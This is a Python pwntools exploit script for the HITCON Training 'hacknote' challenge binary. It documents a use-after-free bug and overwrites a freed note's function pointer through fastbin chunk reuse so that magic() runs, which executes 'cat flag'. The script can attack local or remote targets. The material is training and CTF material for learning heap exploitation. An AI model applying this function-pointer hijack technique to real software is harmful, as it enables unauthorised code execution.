#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
================================================================================
HITCON Training - HackNote Exploit (AI-Enhanced Version)
================================================================================

Target Binary: hacknote (32-bit ELF, x86)
Vulnerability Type: Use-After-Free (UAF)
Architecture: i386 (32-bit Linux)

Binary Protections:
    RELRO:      Partial RELRO
    Stack:      Canary found
    NX:         NX enabled
    PIE:        No PIE (0x8048000)

Vulnerability Analysis:
    The del_note() function frees note structures without nullifying the pointer
    in notelist[]. This creates a dangling pointer that can be exploited through
    heap fastbin manipulation.

Exploitation Strategy:
    1. Allocate two notes (creates 4 heap chunks: 2 structs + 2 contents)
    2. Free both notes (chunks go to fastbin, notelist pointers remain)
    3. Allocate new note with size 8 (reuses freed note struct chunk)
    4. Write magic() address to overwrite function pointer
    5. Print note 0 (triggers call through overwritten function pointer)

Memory Layout:
    note struct: [printnote_ptr (4 bytes)] [content_ptr (4 bytes)]

    After freeing note 0 and note 1:
    fastbin[0x10] -> note1_struct -> note0_struct

    After allocating note with size 8:
    The new note's content buffer reuses note0_struct's memory
    Writing 8 bytes overwrites: [printnote_ptr][content_ptr]

Target Function:
    magic() @ 0x08048986 - executes "cat flag"

Author: AI Security Analysis
Date: 2026-05-10
================================================================================
"""

from pwn import *

# Context setup for 32-bit x86
context.arch = 'i386'
context.os = 'linux'
context.log_level = 'info'

# Configuration
BINARY_PATH = './hacknote'
MAGIC_ADDR = 0x08048986  # Address of magic() function

class HackNoteExploit:
    """Exploit class for HackNote Use-After-Free vulnerability"""

    def __init__(self, target=None, port=None, debug=False):
        """
        Initialize exploit

        Args:
            target: Remote host IP (None for local)
            port: Remote port (None for local)
            debug: Enable GDB debugging
        """
        self.target = target
        self.port = port
        self.debug = debug
        self.io = None

    def connect(self):
        """Establish connection to target"""
        if self.target and self.port:
            self.io = remote(self.target, self.port)
            log.info(f"Connected to {self.target}:{self.port}")
        else:
            self.io = process(BINARY_PATH)
            log.info("Started local process")

            if self.debug:
                gdb.attach(self.io, '''
                    b *0x08048986
                    c
                ''')

    def add_note(self, size, content):
        """
        Add a new note

        Args:
            size: Size of note content
            content: Note content (bytes or str)
        """
        self.io.recvuntil(b":")
        self.io.sendline(b"1")
        self.io.recvuntil(b":")
        self.io.sendline(str(size).encode())
        self.io.recvuntil(b":")
        self.io.sendline(content)
        log.info(f"Added note with size {size}")

    def delete_note(self, idx):
        """
        Delete a note by index

        Args:
            idx: Note index (0-4)
        """
        self.io.recvuntil(b":")
        self.io.sendline(b"2")
        self.io.recvuntil(b":")
        self.io.sendline(str(idx).encode())
        log.info(f"Deleted note {idx}")

    def print_note(self, idx):
        """
        Print a note by index (triggers exploit)

        Args:
            idx: Note index (0-4)
        """
        self.io.recvuntil(b":")
        self.io.sendline(b"3")
        self.io.recvuntil(b":")
        self.io.sendline(str(idx).encode())
        log.info(f"Printing note {idx} (triggering exploit)")

    def exploit(self):
        """
        Execute the Use-After-Free exploit

        Exploitation Flow:
        1. Create two notes to populate heap
        2. Free both notes to create fastbin chain
        3. Allocate new note that reuses freed chunk
        4. Overwrite function pointer with magic() address
        5. Trigger call through overwritten pointer
        """
        log.info("=" * 60)
        log.info("Starting Use-After-Free Exploit")
        log.info("=" * 60)

        # Step 1: Allocate two notes
        # Each note allocates: struct (8 bytes -> 16 chunk) + content buffer
        log.info("Step 1: Allocating two notes...")
        self.add_note(32, b"AAAA")  # Note 0
        self.add_note(32, b"BBBB")  # Note 1

        # Step 2: Free both notes
        # This creates a fastbin chain: note1 -> note0
        # notelist[0] and notelist[1] still point to freed memory
        log.info("Step 2: Freeing both notes...")
        self.delete_note(0)
        self.delete_note(1)

        # Step 3: Allocate new note with size 8
        # malloc(8) -> chunk size 16 (matches freed note struct size)
        # This reuses note0's freed struct as the new note's content buffer
        log.info("Step 3: Allocating malicious note...")
        # Payload: magic() address (4 bytes) + padding
        # This overwrites the printnote function pointer
        payload = p32(MAGIC_ADDR)
        self.add_note(8, payload)  # Note 2 (reuses note0's freed struct)

        # Step 4: Trigger the exploit
        # print_note(0) calls notelist[0]->printnote(notelist[0])
        # But notelist[0] now points to memory we control
        # printnote pointer is now magic() address
        log.info("Step 4: Triggering exploit...")
        self.print_note(0)

        # Get the flag
        log.success("Exploit executed! Reading output...")
        try:
            output = self.io.recvuntil(b"flag", timeout=2)
            log.success(f"Output: {output.decode(errors='ignore')}")
        except:
            pass

        return self.io

    def interactive(self):
        """Enter interactive mode"""
        self.io.interactive()


def main():
    """Main entry point"""
    import argparse

    parser = argparse.ArgumentParser(
        description='HackNote Use-After-Free Exploit',
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="""
Examples:
    Local exploitation:
        python3 exp_ai.py

    Remote exploitation:
        python3 exp_ai.py -t 192.168.1.1 -p 9999

    Debug mode:
        python3 exp_ai.py -d
        """
    )
    parser.add_argument('-t', '--target', help='Remote target IP')
    parser.add_argument('-p', '--port', type=int, help='Remote target port')
    parser.add_argument('-d', '--debug', action='store_true',
                        help='Enable GDB debugging')

    args = parser.parse_args()

    # Create and run exploit
    exploit = HackNoteExploit(
        target=args.target,
        port=args.port,
        debug=args.debug
    )

    try:
        exploit.connect()
        exploit.exploit()

        # Enter interactive mode to see full output
        exploit.interactive()

    except KeyboardInterrupt:
        log.info("Exploit interrupted by user")
    except Exception as e:
        log.error(f"Exploit failed: {e}")
        raise


if __name__ == "__main__":
    main()
